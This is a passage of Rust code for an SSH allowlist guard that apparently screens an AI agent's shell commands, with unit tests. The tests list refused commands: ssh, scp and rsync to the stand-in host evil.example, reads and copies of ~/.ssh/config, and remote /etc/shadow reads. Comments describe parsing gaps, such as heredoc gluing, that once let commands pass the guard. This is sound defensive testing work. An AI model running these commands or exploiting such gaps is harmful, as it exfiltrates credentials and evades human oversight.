    let without_user = spec.rsplit('@').next().unwrap_or(spec);
    host_of_authority(without_user)
}

fn url_authority(spec: &str) -> Option<&str> {
    let (scheme, rest) = spec.split_once("://")?;
    if matches!(
        scheme.to_ascii_lowercase().as_str(),
        "ssh" | "sftp" | "rsync"
    ) {
        Some(rest.split('/').next().unwrap_or(rest))
    } else {
        None
    }
}

fn host_of_authority(authority: &str) -> Option<String> {
    let authority = authority.split('@').next_back().unwrap_or(authority);
    if let Some(rest) = authority.strip_prefix('[') {
        let end = rest.find(']')?;
        let host = &rest[..end];
        return (!host.is_empty()).then(|| normalize_host(host));
    }
    let host = authority.split(':').next().unwrap_or(authority);
    if host.is_empty() {
        None
    } else {
        Some(normalize_host(host))
    }
}

/// The remote host of a `scp`/`rsync` operand, or `None` when the operand is local.
fn remote_host_of_spec(spec: &str) -> Option<String> {
    if spec.contains("://") {
        return extract_host(spec);
    }
    let colon = spec.find(':')?;
    let before = &spec[..colon];
    // `./x:y`, `/x:y`, and an empty prefix are local paths, not remote specs.
    if before.is_empty() || before.contains('/') {
        return None;
    }
    // A single ASCII letter is a Windows drive, not a host.
    if before.len() == 1 && before.chars().all(|c| c.is_ascii_alphabetic()) {
        return None;
    }
    extract_host(spec)
}

/// `rsync` long options that consume the next argument. A long option NOT here (`--archive`,
/// `--verbose`) is a switch and consumes nothing, exactly as on the original list.
const RSYNC_LONG_WITH_ARG: &[&str] = &[
    "--rsh",
    "--exclude",
    "--include",
    "--filter",
    "--files-from",
    "--exclude-from",
    "--include-from",
    "--rsync-path",
    "--password-file",
    "--port",
    "--timeout",
    "--bwlimit",
    "--temp-dir",
    "--partial-dir",
    "--compare-dest",
    "--copy-dest",
    "--link-dest",
    "--backup-dir",
    "--suffix",
    "--chmod",
    "--chown",
    "--usermap",
    "--groupmap",
    "--log-file",
    "--out-format",
    "--info",
    "--debug",
];

/// Whether a copy program's option consumes the next argument.
fn copy_option_takes_value(program: &str, option: &str) -> bool {
    // `--opt=value` carries its value inline; a bare `--opt value` still takes one.
    if option.contains('=') {
        return false;
    }
    if option.starts_with("--") {
        return RSYNC_LONG_WITH_ARG.contains(&option);
    }
    let list: &[char] = if program == "scp" {
        &['c', 'D', 'F', 'i', 'J', 'l', 'o', 'P', 'S']
    } else {
        &['e', 'f', 'T']
    };
    // The SAME rule as the ssh walk (#890 F6): one leading `-` is stripped so a short flag and a
    // long one both reach [`option_takes_next_word`], which is also what recognises an ATTACHED
    // value (`-i/tmp/key.S`) instead of keying on its last character.
    let flags = option.strip_prefix('-').unwrap_or(option);
    option_takes_next_word(flags, list)
}

/// The distinct canonical hosts a comma/whitespace separated value names, for the disagreement
/// notice. Compared, never stored: membership still comes from [`SshPolicy::absorb`].
fn hosts_of(value: &str) -> BTreeSet<String> {
    value
        .split([',', ' ', '\t', '\n'])
        .map(str::trim)
        .filter(|host| !host.is_empty())
        .map(normalize_host)
        .collect()
}

/// A host set as the backticked text the notice quotes.
fn join_hosts(hosts: &BTreeSet<String>) -> String {
    hosts.iter().cloned().collect::<Vec<_>>().join(", ")
}

/// Longest notice line emitted before it is truncated. The row is a plain `Span::styled` with no
/// wrapping machinery of its own; a file listing two hundred hosts should not paint one enormous
/// line across the pane.
const MAX_NOTICE_LEN: usize = 400;

/// Harden one diagnostic line for a rendered span: fold every control character to a space, then
/// bound the length (#782 F2).
///
/// The notice carries operator-hand-edited file content. `hosts_of` already splits on `,`, space,
/// `\t` and `\n`, so only a stray `\r` or ESC survives into the text — and an ESC in a
/// `Span::styled` executes at draw (OSC 52 rewrites the clipboard, CSI clears the screen). The path
/// is folded too, because it comes from `JACK_CONFIG_DIR` rather than from a literal.
///
/// Folding to a space rather than dropping: the pieces are already separated by spaces, so a
/// folded control char cannot glue two hosts together into one misleading token the operator would
/// retype. Truncation keeps the head, which carries the file and the first hosts, and marks itself
/// with `…` so a clipped line is never mistaken for the whole list.
fn harden_line(line: &str) -> String {
    let folded: String = line
        .chars()
        .map(|ch| if ch.is_control() { ' ' } else { ch })
        .collect();
    if folded.chars().count() <= MAX_NOTICE_LEN {
        return folded;
    }
    let head: String = folded.chars().take(MAX_NOTICE_LEN).collect();
    format!("{}…", head.trim_end())
}

/// Canonical form used for allowlist membership: trimmed, bracketed IPv6 unwrapped, lowercased,
/// and a trailing root dot removed.
///
/// `pub(crate)` since #861: the URL latch's host classifier needs the same canonical form, so that
/// `http://localhost./` reads as `localhost` there too, and there is one definition of it.
pub(crate) fn normalize_host(host: &str) -> String {
    let host = host.trim();
    let host = host
        .strip_prefix('[')
        .and_then(|rest| rest.strip_suffix(']'))
        .unwrap_or(host);
    host.trim_end_matches('.').to_ascii_lowercase()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::Path;

    /// A policy carrying the two fixture hosts the command cases name. The built-in list is
    /// empty (see [`DEFAULT_ALLOW_HOSTS`]), so every allow case must come from somewhere
    /// explicit — here, the programmatic form of the `JACK_SSH_ALLOW_HOSTS` override.
    fn policy() -> SshPolicy {
        SshPolicy::default_allowlist().with_extra_hosts(["build.example", "ci-mac.example"])
    }

    fn assert_refused_with(command: &str, needles: &[&str]) {
        let refusal = match policy().check_command(command) {
            Ok(()) => panic!("expected a refusal for {command:?}"),
            Err(refusal) => refusal,
        };
        let reason = refusal.reason();
        for needle in needles {
            assert!(
                reason.contains(needle),
                "reason for {command:?} must contain {needle:?}, got {reason:?}"
            );
        }
        assert!(
            reason.contains("ask the supervisor"),
            "every SSH-guard refusal must tell the model to ask the supervisor: {reason:?}"
        );
    }

    fn assert_allowed(command: &str) {
        if let Err(refusal) = policy().check_command(command) {
            panic!("must not refuse {command:?}: {refusal}");
        }
    }

    /// #779: a heredoc body handed to a NON-shell is DATA. The observed incident was exactly this —
    /// a `python3 - <<'PY'` editing a skill whose Markdown quoted an `ssh <host>` example.
    #[test]
    fn heredoc_data_fed_to_an_interpreter_is_not_a_command() {
        // The reproduction: the python heredoc writes doc text quoting an ssh example.
        assert_allowed(
            "python3 - <<'PY'\n\
             import pathlib\n\
             pathlib.Path('SKILL.md').write_text(\"Deploy: ssh uat.example 'sudo x'\")\n\
             PY",
        );
        // A runbook written by `cat >` is likewise data.
        assert_allowed(
            "cat > docs/runbook.md <<'MD'\n\
             To deploy:\n\
             ssh build.example 'make release'\n\
             MD",
        );
        // `<<-` (tab-stripping) and an unquoted delimiter are still heredocs.
        assert_allowed("node - <<-JS\n\techo('ssh db.example');\n\tJS");
        assert_allowed("ruby - <<RB\nputs 'ssh cache.example'\nRB");
    }

    /// The other side: a heredoc the shell RUNS is a command, so its body is still judged.
    #[test]
    fn heredoc_fed_to_a_shell_or_ssh_is_still_a_command() {
        assert_refused_with(
            "bash <<EOF\nssh evil.example true\nEOF",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "sh <<'EOF'\necho hi\nssh other.example uptime\nEOF",
            &["other.example"],
        );
        // The remote command on an `ssh` heredoc runs on the far side.
        assert_refused_with("ssh evil.example <<EOF\nuptime\nEOF", &["evil.example"]);
        // …while the allowlisted host there is still fine.
        assert_allowed("bash <<EOF\nssh build.example true\nEOF");
    }

    /// #875 v6 (security, HIGH): a heredoc that TERMINATED left no newline, so the line after it
    /// glued onto the redirect target (`/tmp/x` became `/tmp/xssh`) and the `ssh` on that line was
    /// never judged — a fail-OPEN that arrived with #779's own commit (`c088bd7ab`). No failure
    /// surfaced because the prefix `cat` swallowed the glued text as an operand. Every existing
    /// heredoc row ends the command AT the heredoc, where nothing follows to be glued; that is the
    /// gap these rows close.
    ///
    /// RED on origin/main, where all of these are ALLOW. Green here, where `split_heredocs` stands
    /// the newline back in.
    #[test]
    fn a_command_after_a_terminated_heredoc_is_still_judged() {
        // Both spellings of the redirect, spaced and glued: on the broken splitter the target and
        // the next line's first word become one token, whichever way it was written.
        assert_refused_with(
            "cat <<'EOF' > /tmp/x\nbody\nEOF\nssh evil.example uptime",
            &["evil.example"],
        );
        assert_refused_with(
            "cat <<'EOF' > /tmp/x\nbody\nEOF\nssh evil.example uptime",
            &["evil.example"],
        );
        // `<<-` strips tabs and a double-quoted delimiter is still a heredoc: neither may be an
        // escape from the same gluing.
        assert_refused_with(
            "cat <<-EOF > /tmp/x\n\tbody\n\tEOF\nssh evil.example uptime",
            &["evil.example"],
        );
        assert_refused_with(
            "cat <<\"EOF\" > /tmp/x\nbody\nEOF\nssh evil.example uptime",
            &["evil.example"],
        );
        // Every other transport on the following line, not just `ssh`.
        assert_refused_with(
            "python3 - <<'PY'\nprint('x')\nPY\nssh evil.example uptime",
            &["evil.example"],
        );
        assert_refused_with(
            "cat <<'EOF' > /tmp/x\nbody\nEOF\nscp /tmp/a evil.example:/tmp/a",
            &["evil.example"],
        );
        assert_refused_with(
            "cat <<'EOF' > /tmp/x\nbody\nEOF\nrsync -e ssh /tmp/a evil.example:/tmp/",
            &["evil.example"],
        );
        // The heredoc BODY itself is still a command when a shell runs it.
        assert_refused_with(
            "bash <<'EOF'\nssh evil.example uptime\nEOF",
            &["evil.example"],
        );
        // Two heredocs in one command: an ssh after each, and one between them. Security's
        // inference was that a second heredoc is graded against a tail spanning back past the
        // first body, so all three positions are pinned.
        assert_refused_with(
            "cat <<'A' > /tmp/a\none\nA\nssh evil.example\n\
             cat <<'B' > /tmp/b\ntwo\nB\nssh other.example",
            &["evil.example", "other.example"],
        );
        // Controls: the same shape with nothing to refuse stays allowed, so the newline does not
        // invent a refusal.
        assert_allowed("cat <<'EOF' > /tmp/x\nbody\nEOF\nssh build.example");
        assert_allowed("cat <<'EOF' > /tmp/x\nbody\nEOF\nls -l /tmp");
        assert_allowed("cat <<'EOF' > /tmp/x\nbody\nEOF\necho done");
    }

    /// **#876 point 1: an `&` belonging to a REDIRECT is not a separator.**
    ///
    /// `2>&1`, `>&2`, `2>&-` and `&>f` each carry an `&` the shell does not split on. Read as a
    /// lone `&` it becomes a BACKGROUND, which cuts the command in the middle and then refuses the
    /// right side for a background the line never had — the brief's own example is
    /// `grep x f 2>&1 | tail`. Rows pin the SEGMENT COUNT and the separator, so a regression shows
    /// up as a wrong split rather than as a missing word somewhere.
    #[test]
    fn a_redirect_ampersand_is_not_a_separator() {
        // The row the brief names. Two segments, and the second is a PIPE, not a background.
        let segments = judge_segments("grep x f 2>&1 | tail").unwrap();
        assert_eq!(segments.len(), 2, "`2>&1` must not split the command");
        assert_eq!(
            segments[1].sep,
            Some(SepKind::Pipeline),
            "the `|` after `2>&1` is the only separator"
        );

        // Both `stderr` spellings, including the close-fd one.
        for command in ["grep x f >&2", "grep x f 2>&-"] {
            let segments = judge_segments(command).unwrap();
            assert_eq!(segments.len(), 1, "{command:?} must stay ONE segment");
        }

        // `&>f` / `&>>f` send BOTH streams to a local file: the target is a redirect, never a
        // command word, and the command carries on after it.
        for command in ["build &>out.txt", "build &>>out.txt"] {
            let segments = judge_segments(command).unwrap();
            assert_eq!(segments.len(), 1, "{command:?} must stay ONE segment");
            let target = segments[0].words.last().unwrap();
            assert_eq!(target.text, "out.txt");
            assert!(target.redirect, "the `&>` target must be a redirect target");
        }

        // …while a REAL background is still a background, so the rule did not swallow it.
        let segments = judge_segments("sleep 5 & echo done").unwrap();
        assert_eq!(segments.len(), 2);
        assert_eq!(segments[1].sep, Some(SepKind::Background));
    }

    /// **#876 point 2: a heredoc line is not judged, and its delimiter is never an operand.**
    ///
    /// `<<EOF` is consumed with the body, so no surviving word IS the delimiter — marking the last
    /// one was wrong, and in `cat <<EOF | tee out.txt` the last word is `out.txt`, a real operand.
    /// A heredoc line answers `None` instead, which also keeps body lines from being read as
    /// commands and keeps the reported offsets on the raw line the caller tokenises.
    #[test]
    fn a_heredoc_line_is_not_judged_and_keeps_no_delimiter_word() {
        for command in [
            "cat <<EOF | tee out.txt\nbody\nEOF",
            "cat <<'EOF' | tee out.txt\nbody\nEOF",
            "cat <<-\"EOF\" | tee out.txt\n\tbody\n\tEOF",
            // A heredoc with no pipe after it, where `out.txt` is only the redirect target.
            "cat <<EOF > out.txt\nbody\nEOF",
        ] {
            assert!(
                judge_segments(command).is_none(),
                "{command:?} carries a heredoc, so the judge must stand down"
            );
        }
        // An UNTERMINATED heredoc is the same answer: `$((1<<3))` reads `3))` as a delimiter, so
        // its body has no knowable end and the line falls back rather than eating what follows.
        assert!(judge_segments("echo $((1<<3))").is_none());
        // The control: the same command WITHOUT a heredoc is judged.
        assert!(judge_segments("cat > out.txt").is_some());
    }

    /// Data-vs-command is about POSITION: every execution position must keep being judged.
    #[test]
    fn execution_positions_are_still_judged() {
        assert_refused_with("ssh evil.example uptime", &["evil.example"]);
        assert_refused_with("sh -c 'ssh evil.example true'", &["evil.example"]);
        assert_refused_with("bash -lc \"ssh evil.example true\"", &["evil.example"]);
        assert_refused_with("$(ssh evil.example hostname)", &["evil.example"]);
        assert_refused_with("echo $(ssh evil.example hostname)", &["evil.example"]);
        assert_refused_with("cd /tmp && ssh evil.example uptime", &["evil.example"]);
    }

    /// …while the same text in a data position is not a command.
    #[test]
    fn ssh_inside_string_literal_data_is_not_a_command() {
        for command in [
            "echo 'ssh uat.example sudo x'",
            "printf '%s\\n' 'ssh uat.example'",
            "git commit -m 'ssh uat.example is the uat box'",
            "echo \"run ssh uat.example\" > run.sh",
        ] {
            assert_allowed(command);
        }
    }

    #[test]
    fn allowlisted_destinations_are_not_refused() {
        for command in [
            "ssh build.example uptime",
            "ssh ci-mac.example uname -a",
            "ssh -p 22 -i /tmp/key user@build.example true",
            "ssh -o BatchMode=yes -o ConnectTimeout=8 build.example true",
            "scp /tmp/x user@build.example:/tmp/x",
            "scp /tmp/a /tmp/b build.example:path",
            "rsync -e ssh /tmp/src ci-mac.example:/tmp/x",
            "rsync -a ci-mac.example:/tmp/x /tmp/",
            "ssh ssh://user@build.example:22",
            "ssh ssh://ci-mac.example",
            "ssh -W build.example:22 build.example",
            "ssh -J build.example ci-mac.example true",
            "ssh -J build.example,ci-mac.example ci-mac.example true",
            "ssh -o ProxyJump=build.example ci-mac.example true",
            "ssh -o ProxyJump=none ci-mac.example true",
            "scp -J ci-mac.example /tmp/x build.example:/tmp/x",
            "ssh-keyscan ci-mac.example",
            "ssh [::1] true",
            "ssh localhost uptime",
            "ssh 127.0.0.1 true",
            "ssh -G build.example",
            "ssh -V",
            "ssh -h",
            "ssh -Q cipher",
            "FOO=1 ssh build.example true",
            "env FOO=1 ssh ci-mac.example true",
            "timeout 10 ssh build.example true",
            "nohup ssh build.example true",
            "sudo -u root ssh ci-mac.example true",
        ] {
            assert_allowed(command);
        }
    }

    /// The exact words [`ssh_remote_ranges`] ranges, as text — what the #419 latch will skip.
    /// Trimmed: a range carries the separator that ends the word.
    fn ranged(command: &str) -> Vec<String> {
        ssh_remote_ranges(command)
            .into_iter()
            .map(|range| command[range].trim().to_string())
            .collect()
    }

    /// #890 F1: the LOCAL side of a copy is not remote, however remote-SHAPED it looks, and each
    /// operand is judged on its own rather than by its position after the first remote one. The
    /// destination is the most important local path in the command — the whole reason both sides
    /// are walked — so it must stay under the guard.
    #[test]
    fn a_local_copy_destination_is_not_ranged_remote() {
        assert_eq!(
            ranged("scp build:/srv/deploy.sh /tmp/local-copy"),
            ["build:/srv/deploy.sh"]
        );
        assert_eq!(
            ranged("rsync build:/srv/www/ /work/site-mirror"),
            ["build:/srv/www/"]
        );
        // A local path carrying a colon is still local: the prefix has a `/`, so it is no host.
        assert_eq!(
            ranged("scp -r build.example:/srv/x ./here:notes"),
            ["build.example:/srv/x"]
        );
        // …and so is a bare remote-shaped word that IS a local path.
        assert_eq!(
            ranged("scp build.example:/srv/x ~/notes:keep"),
            ["build.example:/srv/x"]
        );
        // A slashless word with a colon is a HOST only by its shape; if a local file of that name
        // exists it is a local path. Fixture name is unique so the rows can run in parallel.
        let fixture = format!("r890fixture{}:notes", std::process::id());
        std::fs::write(&fixture, b"").expect("fixture");
        assert_eq!(
            ranged(&format!("scp build.example:/srv/x {fixture}")),
            ["build.example:/srv/x"]
        );
        let _ = std::fs::remove_file(&fixture);
    }

    /// #890 L1: `-Si /key host cmd` is getopt BUNDLING — `S` carrying the attached value `i` — so the
    /// bundle consumes no word and the remote command behind the destination stays ranged. Pinned
    /// because the reading before it stepped over `/key`, leaving it an operand and the destination
    /// only one word away from being read as a source.
    #[test]
    fn an_attached_bundle_value_leaves_the_remote_command_ranged() {
        assert_eq!(
            ranged("ssh -Si /key build.example /etc/shadow"),
            ["build.example", "/etc/shadow"]
        );
        // The spaced control: here `S` really DOES take the next word, so `/key` is consumed and
        // `build.example` is the destination — only the command behind it is ranged.
        assert_eq!(
            ranged("ssh -S /key build.example /etc/shadow"),
            ["/etc/shadow"]
        );
    }

    /// #890 L2: a TRAILING option after the destination counted its VALUE as an operand, so the
    /// destination was read as a SOURCE and F7's strict source rule ranged a local path. An option
    /// is now skipped together with the value it consumes when looking for a later operand.
    #[test]
    fn a_trailing_option_value_is_not_read_as_an_operand() {
        // #907 M1: under `scp` a trailing `-o Foo` is itself an OPERAND — parsing stopped at the
        // first operand — so `nothere:notes` is a SOURCE, and as a source a bare colon is the
        // ordinary remote form. Both sides range; this row could not see the old under-range
        // because a bare fake host read as a destination either way.
        assert_eq!(
            ranged("scp build.example:/srv/x nothere:notes -o Foo"),
            ["build.example:/srv/x", "nothere:notes"]
        );
        // `rsync` permutes, so there the trailing option really is an option, its value is skipped
        // and `nothere:notes` stays the destination (bare colon, so local): only the source ranges.
        assert_eq!(ranged("rsync build:/x nothere:notes -e ssh"), ["build:/x"]);
        // Controls: an option BETWEEN the operands already worked and still does, and a plain
        // two-operand copy keeps ranging its remote source.
        assert_eq!(
            ranged("scp -o Foo build.example:/srv/x nothere:notes"),
            ["build.example:/srv/x"]
        );
        assert_eq!(ranged("rsync build:notes /tmp/y"), ["build:notes"]);
    }

    /// #907 M1: real `scp` stops option parsing at the FIRST operand, so a trailing `-o Foo` after
    /// the destination is itself an OPERAND and the word before it is still a SOURCE. `rsync`
    /// permutes, so there the same trailing option really is an option and only the source is
    /// remote. Measured on OpenSSH_8.9p1/rsync 3.2.7: `scp f1 abs4 --max-size 1000000` never
    /// creates `abs4` (both are operands), while every rsync spelling creates its destination.
    ///
    /// Under-range direction, so a wrong reading here drops the second host from the #419 latch.
    #[test]
    fn scp_stops_option_parsing_at_the_first_operand_but_rsync_permutes() {
        assert_eq!(
            ranged("scp build:/x build2:notes -o Foo"),
            ["build:/x", "build2:notes"]
        );
        // The older row could not see the reading: `nothere:notes` is a bare fake host that reads
        // as a destination either way. Here BOTH sides are remote, so skipping the value of `-o`
        // runs past the real source and `nothere`'s path never ranges.
        assert_eq!(
            ranged("scp build.example:/srv/x nothere:notes -o Foo"),
            ["build.example:/srv/x", "nothere:notes"]
        );
        // rsync permutes: the trailing option stays an option, so only the source is remote and
        // `local:name` really is the destination.
        assert_eq!(ranged("rsync build:/x local:name -e ssh"), ["build:/x"]);
        // Control: an option BETWEEN the operands is an option for both programs.
        assert_eq!(
            ranged("scp -o Foo build.example:/srv/x nothere:notes"),
            ["build.example:/srv/x"]
        );
    }

    /// #907 M2: after `--` a word is an operand whatever it starts with, for BOTH programs. The
    /// walk `continue`d on `--` and then tested `starts_with('-')` on what followed, so a
    /// dash-named destination was skipped as an option and the source was read as the destination.
    /// Real `scp f1 abs3 -- -dir` fails on `-dir: No such file`, i.e. `-dir` IS the destination.
    #[test]
    fn a_dash_named_operand_after_the_terminator_is_not_an_option() {
        assert_eq!(ranged("scp build:notes -- -dir"), ["build:notes"]);
        assert_eq!(ranged("rsync build:notes -- -dir"), ["build:notes"]);
        // Control: an ordinary two-operand copy after the terminator is unchanged.
        assert_eq!(ranged("scp build:/x /tmp/y -- -v"), ["build:/x"]);
    }

    /// #890 F2: a joined `-oKEY=value` carries its value inline, so it consumes no following word.
    /// The table looks at the flag's LAST character, which for a joined spelling is the last
    /// character of the VALUE — when that happens to be in `SSH_OPTS_WITH_ARG` (`=no` ends in `o`)
    /// the walk stepped over the DESTINATION instead, never saw the host, and took the first remote
    /// word as the destination.
    #[test]
    fn a_joined_o_option_does_not_consume_the_destination() {
        assert_eq!(
            ranged("ssh -oStrictHostKeyChecking=no build.example /srv/deploy.sh"),
            ["/srv/deploy.sh"]
        );
        // The loopback destination is the discriminator when nothing follows it: the bug ate
        // `localhost`, so the remote word became the "destination" and was ranged.
        assert_eq!(
            ranged("ssh -oBatchMode=yes localhost /srv/deploy.sh"),
            Vec::<String>::new()
        );
        // A spaced `-o VALUE` still consumes its separate value word.
        assert_eq!(
            ranged("ssh -o StrictHostKeyChecking=no build.example /srv/deploy.sh"),
            ["/srv/deploy.sh"]
        );
    }

    /// #890 F3: a copy to a loopback target runs on this machine, so its "remote" path is a local
    /// path and stays under the guard — exactly as `ssh localhost 'cat ~/secret'` does.
    #[test]
    fn a_loopback_copy_target_is_not_ranged_remote() {
        assert_eq!(ranged("scp localhost:/srv/a /tmp/b"), Vec::<String>::new());
        assert_eq!(
            ranged("rsync 127.0.0.1:/srv/a /tmp/b"),
            Vec::<String>::new()
        );
        assert_eq!(ranged("rsync [::1]:/srv/a /tmp/b"), Vec::<String>::new());
        // The all-remote copy is untouched by the loopback rule.
        assert_eq!(
            ranged("scp build.example:/srv/a /tmp/b"),
            ["build.example:/srv/a"]
        );
    }

    /// #890 F4, first direction: an option group must NOT eat the destination. Whatever the group
    /// is, the host after it is still the host, and the remote command stays ranged.
    #[test]
    fn an_option_group_never_eats_the_destination() {
        // The regression: `-ti`'s LAST flag takes an argument, so `/key` is its value.
        assert_eq!(
            ranged("ssh -ti /key build.example /etc/shadow"),
            ["/etc/shadow"]
        );
        assert_eq!(
            ranged("ssh -vi /key build.example /etc/shadow"),
            ["/etc/shadow"]
        );
        // Reversed bundle: `t` is now LAST and takes no argument, so nothing is consumed and the
        // key path IS the destination — everything after it is remote text.
        assert_eq!(
            ranged("ssh -it /key build.example /etc/shadow"),
            ["build.example", "/etc/shadow"]
        );
        // The last flag takes no argument, so the group consumes nothing.
        assert_eq!(ranged("ssh -tv build.example /etc/shadow"), ["/etc/shadow"]);
        // An attached value (`-p2222`) consumes nothing.
        assert_eq!(
            ranged("ssh -p2222 build.example /etc/shadow"),
            ["/etc/shadow"]
        );
        // `-oKEY=value` carries its value inline, like `--opt=value`.
        assert_eq!(
            ranged("ssh -oStrictHostKeyChecking=no build.example /etc/shadow"),
            ["/etc/shadow"]
        );
        // A spaced `-o VALUE` does consume its separate value word.
        assert_eq!(
            ranged("ssh -o StrictHostKeyChecking=no build.example /etc/shadow"),
            ["/etc/shadow"]
        );
    }

    /// #890 F4, second direction: with a LOOPBACK destination nothing is left to guard, which is
    /// what makes each of these a discriminating row — the eaten destination hides the loopback.
    #[test]
    fn a_loopback_destination_survives_every_option_spelling() {
        for command in [
            "ssh -ti /key localhost cat /etc/shadow",
            "ssh -vi /key localhost cat /etc/shadow",
            "ssh -tv localhost cat /etc/shadow",
            "ssh -p2222 localhost cat /etc/shadow",
            "ssh -oStrictHostKeyChecking=no localhost cat /etc/shadow",
            "ssh -o StrictHostKeyChecking=no localhost cat /etc/shadow",
        ] {
            assert_eq!(ranged(command), Vec::<String>::new(), "for {command}");
        }
    }

    /// #890 F4 on the COPY side: the same bundle rule, so a key path that is itself remote-SHAPED
    /// is not mistaken for a remote operand, and an attached value still consumes nothing.
    #[test]
    fn a_copy_option_group_does_not_eat_an_operand() {
        // `-ri`: the last flag takes the key, so `build:/key` is the key, not an operand.
        assert_eq!(
            ranged("scp -ri build:/key build.example:/x /tmp/y"),
            ["build.example:/x"]
        );
        // `-Pr`: the last flag takes nothing, so it consumes nothing.
        assert_eq!(
            ranged("scp -Pr build.example:/x /tmp/y"),
            ["build.example:/x"]
        );
        // An attached value consumes nothing on this side either.
        assert_eq!(
            ranged("rsync -e2222 build.example:/x /tmp/y"),
            ["build.example:/x"]
        );
        // …and `rsync -e ssh` still consumes its separate value.
        assert_eq!(
            ranged("rsync -e ssh build.example:/x /tmp/y"),
            ["build.example:/x"]
        );
    }

    /// #890 A1: a bare `name:notes` destination is LOCAL by syntax, not by the file happening to
    /// exist. A copy destination usually does not exist yet, so `Path::exists` alone lets it
    /// through, and a colon alone does not make a host.
    #[test]
    fn a_bare_colon_name_destination_is_local_by_syntax() {
        assert_eq!(
            ranged("scp build.example:/srv/x nothere:notes"),
            ["build.example:/srv/x"]
        );
        // A DOTTED prefix is still a host, even ahead of a bare, slashless path.
        assert_eq!(
            ranged("scp build.example:/srv/x build.example:notes"),
            ["build.example:/srv/x", "build.example:notes"]
        );
        // `user@host:path` is always a host form.
        assert_eq!(
            ranged("scp build.example:/srv/x user@nothere:notes"),
            ["build.example:/srv/x", "user@nothere:notes"]
        );
    }

    /// #890 F5: an ATTACHED value is recognised by the flag that OPENS it, not by the character
    /// its value happens to end with. Keying on the value's last character eats the destination, so
    /// the first remote word is read as the destination and the remote command drops out of the
    /// latch — the dangerous direction. Measured on the base tree as `["/etc/shadow"]`, on head `[]`.
    #[test]
    fn an_attached_value_never_eats_the_destination() {
        for command in [
            // ends in `e`, itself a value-taking flag.
            "ssh -Jbastion.example build.example /etc/shadow",
            // ends in `m`…
            "ssh -i/home/u/.ssh/key.pem build.example /etc/shadow",
            // an attached value with no directory part at all.
            "ssh -ikey.pem build.example /etc/shadow",
            // `F` is in the table, and this value ends in a letter that is too.
            "ssh -F/home/u/.ssh/config build.example /etc/shadow",
            // …and one whose last character is NOT in the table, which the old row covered.
            "ssh -i/home/u/key build.example /etc/shadow",
        ] {
            assert_eq!(ranged(command), ["/etc/shadow"], "for {command}");
        }
    }

    /// #890 F6: the identical fault on the copy side, where a swallowed word takes an operand with
    /// it — and a dropped remote SOURCE is a copy whose remote side goes unguarded.
    #[test]
    fn an_attached_copy_value_never_eats_an_operand() {
        for command in [
            "scp -i/tmp/key.S build:/x /tmp/y",
            "scp -i./k build:/x /tmp/y",
        ] {
            assert_eq!(ranged(command), ["build:/x"], "for {command}");
        }
        // …and the dotted-host spelling keeps working.
        assert_eq!(
            ranged("scp -i/tmp/key.S host.example:/x /tmp/y"),
            ["host.example:/x"]
        );
    }

    /// #890 F7: A1's bare-colon relaxation belongs to the DESTINATION only. As a SOURCE,
    /// `host:path` with a bare path is the ordinary remote form (`scp build:notes /tmp/y` means
    /// "fetch `~/notes` off `build`"), so calling it local loses the source entirely.
    #[test]
    fn a_bare_colon_source_is_remote_even_though_it_is_local_as_a_destination() {
        assert_eq!(ranged("scp build:notes /tmp/y"), ["build:notes"]);
        assert_eq!(ranged("rsync build:notes /tmp/y"), ["build:notes"]);
        assert_eq!(ranged("scp build:notes nothere:notes"), ["build:notes"]);
        // The destination side keeps the relaxation, which is what A1 was for.
        assert_eq!(
            ranged("scp build.example:/srv/x nothere:notes"),
            ["build.example:/srv/x"]
        );
    }

    #[test]
    fn unallowlisted_destinations_are_refused_and_named() {
        assert_refused_with(
            "ssh evil.example uptime",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "ssh -p 22 -i key user@evil.example true",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "scp src user@evil.example:/tmp/x",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with("scp src evil.example:path", &["evil.example"]);
        assert_refused_with(
            "rsync -e ssh src evil.example:/p",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "ssh ssh://user@evil.example:22",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with("ssh user@[2001:db8::1] true", &["2001:db8::1"]);
        assert_refused_with("ssh -- evil.example", &["evil.example"]);
        assert_refused_with("ssh -W evil.example:22 build.example", &["evil.example"]);
        assert_refused_with(
            "ssh -J evil.example build.example true",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "ssh -J build.example,evil.example ci-mac.example true",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "ssh -o ProxyJump=evil.example build.example true",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with(
            "scp -J evil.example /tmp/x build.example:/tmp/x",
            &["evil.example", "not on the allowlist"],
        );
        assert_refused_with("ssh-keyscan evil.example", &["evil.example"]);
        assert_refused_with("FOO=1 ssh evil.example", &["evil.example"]);
        assert_refused_with("bash -c 'ssh evil.example'", &["evil.example"]);
        assert_refused_with("sh -lc 'ssh evil.example'", &["evil.example"]);
        assert_refused_with("echo ok; ssh evil.example", &["evil.example"]);
        assert_refused_with(
            "ssh-keycan 2>/dev/null; ssh evil.example",
            &["evil.example"],
        );
    }

    #[test]
    fn an_ssh_with_no_provable_destination_is_refused_by_default() {
        assert_refused_with("ssh -o BatchMode=yes", &["Denying by default"]);
        assert_refused_with("ssh", &["Denying by default"]);
        assert_refused_with("sftp -p 22", &["Denying by default"]);
    }

    #[test]
    fn ssh_config_reads_are_refused() {
        for command in [
            "cat ~/.ssh/config",
            "cat $HOME/.ssh/config",
            "cat ${HOME}/.ssh/config",
            "less ~/.ssh/config",
            "more ~/.ssh/config",
            "head -n 5 ~/.ssh/config",
            "tail -n 5 ~/.ssh/config",
            "grep -i '^Host' ~/.ssh/config",
            "rg -n '^Host' ~/.ssh/config",
            "find ~/.ssh -name config -exec cat {} \\;",
            "find ~/.ssh -type f",
            "strings ~/.ssh/config",
            "awk '{print}' ~/.ssh/config",
            "sed -n '1,5p' ~/.ssh/config",
            "xxd ~/.ssh/config",
            "od -c ~/.ssh/config",
            "source ~/.ssh/config",
            ". ~/.ssh/config",
            "base64 ~/.ssh/config",
            "cp ~/.ssh/config /tmp/x",
            "cat /opt/fixture/.ssh/config",
            "cat .ssh/config",
            "strings ~/.ssh/*config*",
            "grep -r Host ~/.ssh",
            "cat ~/.ssh/ssh_config",
            "cat ~/.ssh/config.d/anything",
            "< ~/.ssh/config",
